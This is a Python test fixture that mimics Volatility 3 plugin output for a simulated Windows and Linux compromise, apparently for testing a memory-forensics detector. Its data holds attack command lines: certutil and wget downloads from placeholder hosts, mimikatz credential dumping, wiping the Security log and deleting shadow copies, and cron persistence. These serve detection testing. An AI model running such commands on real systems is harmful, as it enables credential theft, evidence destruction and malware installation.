"""
Test scenarios in the exact shape ``vol -r json`` produces for Volatility 3 v2.28:
a list of row dicts keyed by the plugin's real column names, with ``__children``,
integers for addresses/masks/PIDs, booleans, ISO timestamps and null for absent values.

WINDOWS_COMPROMISED tells one attack story:
  explorer -> fake svchost.exe from %TEMP% (PID 3000) with an injected PE and a C2 socket on 4444
  WmiPrvSE -> powershell -enc (PID 2100): AMSI string in injected memory, ETW patched, beacon
  powershell -> cmd -> certutil download; cmd -> mimi.exe (PID 3100) reads lsass with SeDebug enabled
  persistence via a Run key, a service and a scheduled task; lsass.dmp and loot.zip on disk
It also contains benign look-alikes that must NOT fire (exited processes, AV reading lsass,
svchost on RPC, chrome with many HTTPS connections, the process's own exe missing from InInit).
"""

from __future__ import annotations

from typing import Dict, List


def row(**kw) -> dict:
    kw.setdefault("__children", [])
    return kw


T0 = "2026-11-30T09:00:00+00:00"


def ts(minute: int) -> str:
    return f"2026-11-30T09:{minute:02d}:00+00:00"


def _ps(pid, ppid, name, minute, exit_time=None, session=1):
    return row(**{"PID": pid, "PPID": ppid, "ImageFileName": name, "Offset(V)": 0xFFFF800000000000 + pid,
                  "Threads": 5, "Handles": 100, "SessionId": session, "Wow64": False, "CreateTime": ts(minute),
                  "ExitTime": exit_time, "File output": "Disabled"})


PROCS = [
    (4, 0, "System", 0), (300, 4, "smss.exe", 0), (400, 300, "csrss.exe", 0), (500, 300, "wininit.exe", 0),
    (600, 500, "services.exe", 0), (612, 500, "lsass.exe", 0), (700, 600, "svchost.exe", 1),
    (800, 600, "MsMpEng.exe", 1), (1500, 1400, "explorer.exe", 2), (2000, 700, "WmiPrvSE.exe", 5),
    (2100, 2000, "powershell.exe", 6), (2200, 2100, "cmd.exe", 7), (2300, 2200, "certutil.exe", 8),
    (3000, 1500, "svchost.exe", 9), (3100, 2200, "mimi.exe", 10), (3200, 2200, "wevtutil.exe", 11),
    (4000, 1500, "chrome.exe", 3),
]

EXE_PATHS = {
    4: "", 300: r"\SystemRoot\System32\smss.exe", 400: r"C:\Windows\system32\csrss.exe",
    500: r"C:\Windows\system32\wininit.exe", 600: r"C:\Windows\system32\services.exe",
    612: r"C:\Windows\system32\lsass.exe", 700: r"C:\Windows\system32\svchost.exe",
    800: r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe",
    1500: r"C:\Windows\Explorer.EXE", 2000: r"C:\Windows\system32\wbem\wmiprvse.exe",
    2100: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 2200: r"C:\Windows\system32\cmd.exe",
    2300: r"C:\Windows\system32\certutil.exe", 3000: r"C:\Users\bob\AppData\Local\Temp\svchost.exe",
    3100: r"C:\Users\bob\Downloads\mimi.exe", 3200: r"C:\Windows\system32\wevtutil.exe",
    4000: r"C:\Program Files\Google\Chrome\Application\chrome.exe",
}

CMDLINES = {
    700: r"C:\Windows\system32\svchost.exe -k RPCSS -p",
    1500: r"C:\Windows\Explorer.EXE",
    2100: "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    2200: r'cmd.exe /c certutil -urlcache -f http://203.0.113.9/a.exe "C:\Users\bob\AppData\Local\Temp\a.exe"',
    2300: r"certutil  -urlcache -f http://203.0.113.9/a.exe C:\Users\bob\AppData\Local\Temp\a.exe",
    3000: r"C:\Users\bob\AppData\Local\Temp\svchost.exe -k netsvcs",
    3100: r"C:\Users\bob\Downloads\mimi.exe privilege::debug sekurlsa::logonpasswords exit",
    3200: "wevtutil cl Security & vssadmin delete shadows /all /quiet",
    4000: r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer',
}


def _hex(text: str, pad: int = 64) -> str:
    data = text.encode() + b"\x00" * max(0, pad - len(text))
    return " ".join(f"{b:02x}" for b in data[:pad])


def _net(pid, owner, laddr, lport, faddr, fport, state, minute, proto="TCPv4"):
    return row(Offset=0xA000 + pid + fport, Proto=proto, LocalAddr=laddr, LocalPort=lport, ForeignAddr=faddr,
               ForeignPort=fport, State=state, PID=pid, Owner=owner, Created=ts(minute))


WINDOWS_COMPROMISED: Dict[str, List[dict]] = {
    "windows.info": [row(Variable="Kernel Base", Value="0xf80000000000"), row(Variable="Is64Bit", Value="True"),
                     row(Variable="NtSystemRoot", Value=r"C:\Windows"), row(Variable="NtMajorVersion", Value="10"),
                     row(Variable="NtBuildLab", Value="19041.1.amd64fre.vb_release.191206-1406")],
    "windows.pslist": [_ps(*p) for p in PROCS],
    "windows.psscan": [_ps(*p) for p in PROCS] + [_ps(3300, 4, "rootkit.exe", 12),
                                                   _ps(3400, 1500, "notepad.exe", 1, exit_time=ts(4))],
    "windows.cmdline": [row(PID=pid, Process=name, Args=CMDLINES.get(pid, EXE_PATHS.get(pid) or None))
                        for pid, _, name, _ in PROCS],
    "windows.dlllist": [row(PID=pid, Process=name, Base=0x7FF600000000 + pid * 0x1000000, Size=0x100000,
                            Name=name, Path=EXE_PATHS[pid], LoadCount=None, LoadTime=ts(m), **{"File output": "Disabled"})
                        for pid, _, name, m in PROCS if EXE_PATHS.get(pid)]
                       + [row(PID=2100, Process="powershell.exe", Base=0x7FFA00000000, Size=0x200000,
                              Name="kernel32.dll", Path=r"C:\Windows\System32\kernel32.dll", LoadCount=None,
                              LoadTime=ts(6), **{"File output": "Disabled"})],
    "windows.netscan": [
        _net(700, "svchost.exe", "10.0.0.20", 50000, "10.0.0.5", 135, "ESTABLISHED", 2),
        _net(700, "svchost.exe", "0.0.0.0", 135, "0.0.0.0", 0, "LISTENING", 1),
        _net(3000, "svchost.exe", "10.0.0.20", 50100, "198.51.100.7", 4444, "ESTABLISHED", 9),
        _net(2100, "powershell.exe", "10.0.0.20", 50200, "203.0.113.9", 8080, "ESTABLISHED", 6),
    ] + [_net(4000, "chrome.exe", "10.0.0.20", 51000 + i, f"142.250.0.{i}", 443, "ESTABLISHED", 3) for i in range(6)],
    "windows.malware.malfind": [
        row(PID=3000, Process="svchost.exe", **{"Start VPN": 0x1C0000, "End VPN": 0x1C0FFF}, Tag="VadS",
            Protection="PAGE_EXECUTE_READWRITE", CommitCharge=1, PrivateMemory=1, **{"File output": "Disabled"},
            Notes=None, Hexdump="4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00", Disasm="dec ebp; pop edx"),
        row(PID=2100, Process="powershell.exe", **{"Start VPN": 0x2A0000, "End VPN": 0x2A0FFF}, Tag="VadS",
            Protection="PAGE_EXECUTE_READWRITE", CommitCharge=1, PrivateMemory=1, **{"File output": "Disabled"},
            Notes=None, Hexdump=_hex("..AmsiScanBuffer.patch"), Disasm="xor eax, eax; ret"),
        row(PID=4000, Process="chrome.exe", **{"Start VPN": 0x4830000, "End VPN": 0x4830FFF}, Tag="VadS",
            Protection="PAGE_EXECUTE_READWRITE", CommitCharge=1, PrivateMemory=1, **{"File output": "Disabled"},
            Notes=None, Hexdump="00 00 00 00 00 00 00 00", Disasm="add byte ptr [rax], al"),
    ],
    "windows.malware.psxview": [
        # Real Volatility 2.28 shape: one row per offset, string booleans, "" for no exit time.
        row(Name="lsass.exe", PID=612, pslist="True", psscan="False", thrdscan="True", csrss="True",
            **{"Offset(Virtual)": 0xFA8001, "Exit Time": ""}),
        row(Name="lsass.exe", PID=612, pslist="False", psscan="True", thrdscan="False", csrss="False",
            **{"Offset(Virtual)": 0x3E8001, "Exit Time": ""}),
        row(Name="lsass.exe", PID=612, pslist=True, psscan=True, thrdscan=True, csrss=True, **{"Exit Time": None}),
        row(Name="rootkit.exe", PID=3300, pslist=False, psscan=True, thrdscan=True, csrss=False,
            **{"Exit Time": None}),
        row(Name="notepad.exe", PID=3400, pslist=False, psscan=True, thrdscan=False, csrss=False,
            **{"Exit Time": ts(4)}),
    ],
    "windows.handles": [
        row(PID=3100, Process="mimi.exe", Offset=0xB001, HandleValue=0x1A4, Type="Process", GrantedAccess=0x1010,
            Name="lsass.exe Pid 612"),
        row(PID=800, Process="MsMpEng.exe", Offset=0xB002, HandleValue=0x2A4, Type="Process",
            GrantedAccess=0x1FFFFF, Name="lsass.exe Pid 612"),
        row(PID=1500, Process="explorer.exe", Offset=0xB003, HandleValue=0x3A4, Type="Process",
            GrantedAccess=0x1000, Name="lsass.exe Pid 612"),
        row(PID=3100, Process="mimi.exe", Offset=0xB004, HandleValue=0x4A4, Type="Thread", GrantedAccess=0x1FFFFF,
            Name="Tid 1504 Pid 1500"),
        row(PID=3100, Process="mimi.exe", Offset=0xB005, HandleValue=0x5A4, Type="Token", GrantedAccess=0xF01FF,
            Name=""),
    ],
    "windows.privileges": [
        row(PID=3100, Process="mimi.exe", Value=20, Privilege="SeDebugPrivilege", Attributes="Present,Enabled",
            Description="Debug programs"),
        row(PID=612, Process="lsass.exe", Value=20, Privilege="SeDebugPrivilege",
            Attributes="Present,Enabled,Default", Description="Debug programs"),
        row(PID=1500, Process="explorer.exe", Value=29, Privilege="SeImpersonatePrivilege", Attributes="Present",
            Description="Impersonate a client after authentication"),
    ],
    "windows.malware.ldrmodules": [
        row(Pid=3000, Process="svchost.exe", Base=0x7FF603000000, InLoad=True, InInit=False, InMem=True,
            MappedPath=r"\Users\bob\AppData\Local\Temp\svchost.exe"),
        row(Pid=3000, Process="svchost.exe", Base=0x180000000, InLoad=False, InInit=False, InMem=False,
            MappedPath=r"\Users\bob\AppData\Local\Temp\inj.dll"),
        row(Pid=1500, Process="explorer.exe", Base=0x7FF601500000, InLoad=True, InInit=False, InMem=True,
            MappedPath=r"\Windows\explorer.exe"),
    ],
    "windows.malware.hollowprocesses": [],
    "windows.malware.suspicious_threads": [
        row(Process="svchost.exe", PID=3000, TID=3004, Context="Start address", Address=0x1C0010,
            **{"VAD Path": None}, Note="Thread start address is in a non-image VAD")],
    "windows.malware.pebmasquerade": [],
    "windows.etwpatch": [row(PID=2100, Process="powershell.exe", DLL="ntdll.dll", Function="EtwEventWrite",
                             Offset=0x7FFA10001000, Opcode="c3")],
    "windows.svcscan": [
        row(Offset=0xC001, Order=1, PID=None, Start="SERVICE_AUTO_START", State="SERVICE_STOPPED",
            Type="SERVICE_WIN32_OWN_PROCESS", Name="updsvc", Display="Update Service",
            Binary=r"C:\Users\bob\AppData\Local\Temp\upd.exe", **{"Binary (Registry)": None}, Dll=None),
        row(Offset=0xC002, Order=2, PID=700, Start="SERVICE_AUTO_START", State="SERVICE_RUNNING",
            Type="SERVICE_WIN32_SHARE_PROCESS", Name="RpcSs", Display="Remote Procedure Call (RPC)",
            Binary=r"C:\Windows\system32\svchost.exe -k rpcss -p", **{"Binary (Registry)": None},
            Dll=r"C:\Windows\system32\rpcss.dll"),
    ],
    "windows.registry.scheduled_tasks": [
        row(**{"Task Name": "Updater", "Principal ID": "Author", "Display Name": None, "Enabled": True,
               "Creation Time": ts(12), "Last Run Time": ts(13), "Last Successful Run Time": ts(13),
               "Trigger Type": "Logon", "Trigger Description": "At logon", "Action Type": "Exec",
               "Action": "powershell.exe", "Action Arguments": "-w hidden -enc SQBFAFgA",
               "Action Context": "Author", "Working Directory": None, "Key Name": "{GUID-1}"}),
        row(**{"Task Name": "GoogleUpdateTaskMachineCore", "Principal ID": "Author", "Display Name": None,
               "Enabled": True, "Creation Time": ts(0), "Last Run Time": ts(1), "Last Successful Run Time": ts(1),
               "Trigger Type": "Daily", "Trigger Description": "Daily", "Action Type": "Exec",
               "Action": r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe", "Action Arguments": "/c",
               "Action Context": "Author", "Working Directory": None, "Key Name": "{GUID-2}"}),
    ],
    "windows.filescan": [
        row(Offset=0xD001, Name=r"\Users\bob\Desktop\loot.zip"),
        row(Offset=0xD002, Name=r"\Windows\Temp\lsass.dmp"),
        row(Offset=0xD003, Name=r"\Users\bob\Downloads\mimi.exe"),
        row(Offset=0xD004, Name=r"\Windows\System32\kernel32.dll"),
        row(Offset=0xD005, Name=r"\Users\bob\AppData\Local\Temp\a.exe"),
        row(Offset=0xD006, Name=r"\Users\bob\AppData\Local\Temp\hibsys.WNCRYT"),
        row(Offset=0xD007, Name=r"\Users\bob\Desktop\@WanaDecryptor@.bmp"),
    ],
    "windows.ssdt": [row(Index=0, Address=0xF80001000000, Module="ntoskrnl", Symbol="NtAccessCheck"),
                     row(Index=1, Address=0xF80009990000, Module=None, Symbol=None)],
    "windows.callbacks": [
        row(Type="PspCreateProcessNotifyRoutine", Callback=0xF80002000000, Module="WdFilter", Symbol=None,
            Detail=None),
        row(Type="PspLoadImageNotifyRoutine", Callback=0xFFFFF80009991000, Module=None, Symbol=None, Detail=None)],
    "windows.iat": [
        row(PID=2100, Name="powershell.exe", Library="kernel32.dll", Bound=False, Function="VirtualAlloc",
            Address=0x2A0100),
        row(PID=2100, Name="powershell.exe", Library="kernel32.dll", Bound=False, Function="CreateFileW",
            Address=0x7FFA00001000)],
    "windows.modules": [row(Offset=0xE001, Base=0xF80001000000, Size=0x1000000, Name="ntoskrnl.exe",
                            Path=r"\SystemRoot\system32\ntoskrnl.exe", **{"File output": "Disabled"})],
    "windows.modscan": [row(Offset=0xE001, Base=0xF80001000000, Size=0x1000000, Name="ntoskrnl.exe",
                            Path=r"\SystemRoot\system32\ntoskrnl.exe", **{"File output": "Disabled"}),
                        row(Offset=0xE009, Base=0xF80009990000, Size=0x10000, Name="rk.sys",
                            Path=r"\??\C:\Windows\Temp\rk.sys", **{"File output": "Disabled"})],
    "windows.registry.hivelist": [row(Offset=0x1000, FileFullPath=r"\REGISTRY\MACHINE\SYSTEM",
                                      **{"File output": "Disabled"})],
    "windows.registry.hivescan": [row(Offset=0x1000)],
    "windows.registry.getcellroutine": [],
    "windows.registry.userassist": [
        row(**{"Hive Offset": 0x2000, "Hive Name": r"\??\C:\Users\bob\ntuser.dat", "Path": "UserAssist",
               "Last Write Time": ts(5), "Type": "Value", "Name": r"%windir%\system32\cmd.exe", "ID": None,
               "Count": 3, "Focus Count": 1, "Time Focused": None, "Last Updated": ts(7), "Raw Data": None})],
    "windows.registry.amcache": [row(EntryType="File", Path=r"c:\users\bob\downloads\mimi.exe", Company=None,
                                     LastModifyTime=ts(9), LastModifyTime2=None, InstallTime=None,
                                     CompileTime=None, SHA1="deadbeef", Service=None, ProductName=None,
                                     ProductVersion=None)],
    "windows.shimcachemem": [row(Order=1, **{"Last Modified": ts(8), "Last Update": None, "Exec Flag": True,
                                             "File Size": None,
                                             "File Path": r"C:\Users\bob\AppData\Local\Temp\a.exe"})],
    "windows.sessions": [],
    "windows.pstree": [],
    "windows.getsids": [],
    "windows.envars": [row(PID=1500, Process="explorer.exe", Block=0x1000, Variable="RAR password", Value="hunter2"),
                       row(PID=2200, Process="cmd.exe", Block=0x2000, Variable="RAR password", Value="hunter2"),
                       row(PID=2200, Process="cmd.exe", Block=0x2000, Variable="Path", Value=r"C:\Windows")],
    "windows.cmdscan": [row(PID=2200, Process="cmd.exe", ConsoleInfo=0x3000, Property="_COMMAND_HISTORY.CommandCount",
                            Address=None, Data="2"),
                        row(PID=2200, Process="cmd.exe", ConsoleInfo=0x3000,
                            Property="_COMMAND_HISTORY.CommandBucket_Command_0", Address=0x3100, Data="env")],
    "windows.consoles": [],
    "windows.devicetree": [],
    # windows.vadinfo deliberately missing: vad_exec_private must be reported as skipped, not silently empty.
    "windows.registry.printkey__Software_Microsoft_Windows_CurrentVersion_Run": [
        row(**{"Last Write Time": ts(12), "Hive Offset": 0x2000, "Type": "Key",
               "Key": r"\??\C:\Users\bob\ntuser.dat\Software\Microsoft\Windows\CurrentVersion\Run",
               "Name": "Run", "Data": None, "Volatile": False}),
        row(**{"Last Write Time": ts(12), "Hive Offset": 0x2000, "Type": "REG_SZ",
               "Key": r"\??\C:\Users\bob\ntuser.dat\Software\Microsoft\Windows\CurrentVersion\Run",
               "Name": "Updater", "Data": '"C:\\Users\\bob\\AppData\\Local\\Temp\\upd.exe"', "Volatile": False})],
}


WINDOWS_CLEAN: Dict[str, List[dict]] = {
    "windows.info": WINDOWS_COMPROMISED["windows.info"],
    "windows.pslist": [_ps(*p) for p in PROCS if p[0] in (4, 300, 400, 500, 600, 612, 700, 800, 1500, 4000)],
    "windows.cmdline": [row(PID=pid, Process=name, Args=CMDLINES.get(pid, EXE_PATHS.get(pid) or None))
                        for pid, _, name, _ in PROCS if pid in (700, 1500, 4000)],
    "windows.dlllist": [r for r in WINDOWS_COMPROMISED["windows.dlllist"]
                        if r["PID"] in (300, 400, 500, 600, 612, 700, 800, 1500, 4000)],
    "windows.netscan": [r for r in WINDOWS_COMPROMISED["windows.netscan"] if r["PID"] in (700, 4000)],
    "windows.malware.psxview": WINDOWS_COMPROMISED["windows.malware.psxview"][:1],
    "windows.handles": WINDOWS_COMPROMISED["windows.handles"][1:3],
    "windows.privileges": WINDOWS_COMPROMISED["windows.privileges"][1:],
    "windows.malware.malfind": [],
    "windows.filescan": [WINDOWS_COMPROMISED["windows.filescan"][3]],
    "windows.svcscan": WINDOWS_COMPROMISED["windows.svcscan"][1:],
}


LINUX_COMPROMISED: Dict[str, List[dict]] = {
    "banners.Banners": [row(Offset=0x1000, Banner="Linux version 5.15.0-91-generic (buildd@lcy02) #101-Ubuntu SMP")],
    "linux.pslist": [
        row(**{"OFFSET (V)": 0x1, "PID": 1, "TID": 1, "PPID": 0, "COMM": "systemd", "UID": 0, "GID": 0, "EUID": 0,
               "EGID": 0, "CREATION TIME": T0, "File output": "Disabled"}),
        row(**{"OFFSET (V)": 0x2, "PID": 2, "TID": 2, "PPID": 0, "COMM": "kthreadd", "UID": 0, "GID": 0, "EUID": 0,
               "EGID": 0, "CREATION TIME": T0, "File output": "Disabled"}),
        row(**{"OFFSET (V)": 0x3, "PID": 90, "TID": 90, "PPID": 2, "COMM": "kworker/0:1", "UID": 0, "GID": 0,
               "EUID": 0, "EGID": 0, "CREATION TIME": T0, "File output": "Disabled"}),
        row(**{"OFFSET (V)": 0x4, "PID": 700, "TID": 700, "PPID": 1, "COMM": "sshd", "UID": 0, "GID": 0, "EUID": 0,
               "EGID": 0, "CREATION TIME": ts(1), "File output": "Disabled"}),
        row(**{"OFFSET (V)": 0x5, "PID": 1337, "TID": 1337, "PPID": 1, "COMM": "kdevtmpfsi", "UID": 1000,
               "GID": 1000, "EUID": 1000, "EGID": 1000, "CREATION TIME": ts(9), "File output": "Disabled"}),
    ],
    "linux.psaux": [row(PID=1337, PPID=1, COMM="kdevtmpfsi", ARGS="/tmp/.x/kdevtmpfsi -o pool.example:3333"),
                    row(PID=700, PPID=1, COMM="sshd", ARGS="/usr/sbin/sshd -D")],
    "linux.psscan": [row(**{"OFFSET (P)": 0x9, "PID": 1400, "TID": 1400, "PPID": 1, "COMM": "hidden_bd",
                            "EXIT_STATE": "TASK_RUNNING"}),
                     row(**{"OFFSET (P)": 0xA, "PID": 1500, "TID": 1500, "PPID": 1, "COMM": "oldjob",
                            "EXIT_STATE": "EXIT_DEAD"})],
    "linux.sockstat": [row(NetNS=1, **{"Process Name": "kdevtmpfsi"}, PID=1337, TID=1337, FD=4,
                           **{"Sock Offset": 0x1}, Family="AF_INET", Type="STREAM", Proto="TCP",
                           **{"Source Addr": "10.0.0.30", "Source Port": 40000, "Destination Addr": "198.51.100.7",
                              "Destination Port": 4444}, State="ESTABLISHED", Filter=None),
                       row(NetNS=1, **{"Process Name": "systemd"}, PID=1, TID=1, FD=9, **{"Sock Offset": 0x2},
                           Family="AF_UNIX", Type="STREAM", Proto=None,
                           **{"Source Addr": "/run/systemd/notify", "Source Port": None, "Destination Addr": None,
                              "Destination Port": None}, State="LISTEN", Filter=None)],
    "linux.bash": [row(PID=1200, Process="bash", CommandTime=ts(8),
                       Command="wget http://198.51.100.7/k -O /tmp/.x/kdevtmpfsi && chmod +x /tmp/.x/kdevtmpfsi"),
                   row(PID=1200, Process="bash", CommandTime=ts(9),
                       Command="(crontab -l; echo '* * * * * /tmp/.x/kdevtmpfsi') | crontab -")],
    "linux.envars": [row(PID=1337, PPID=1, COMM="kdevtmpfsi", KEY="LD_PRELOAD", VALUE="/tmp/.x/libhide.so")],
    "linux.lsof": [row(PID=1337, TID=1337, Process="kdevtmpfsi", FD=3, Path="/tmp/.x/libhide.so", Device="8:1",
                       Inode=1, Type="REG", Mode="-r--", Changed=None, Modified=None, Accessed=None, Size=100)],
    "linux.malware.check_syscall": [
        row(**{"Table Address": 0xFFFF1, "Table Name": "64bit", "Index": 0, "Handler Address": 0xFFFF2,
               "Handler Symbol": "__x64_sys_read"}),
        row(**{"Table Address": 0xFFFF1, "Table Name": "64bit", "Index": 62, "Handler Address": 0xDEAD,
               "Handler Symbol": None})],
    "linux.malware.check_modules": [],
    "linux.malware.hidden_modules": [row(Offset=0xC0DE, **{"Module Name": "diamorphine", "Code Size": 0x4000,
                                                           "Taints": "OOT_MODULE,UNSIGNED_MODULE",
                                                           "Load Arguments": "", "File Output": "Disabled"})],
    "linux.lsmod": [],
    "linux.malware.malfind": [],
    "linux.library_list": [],
}
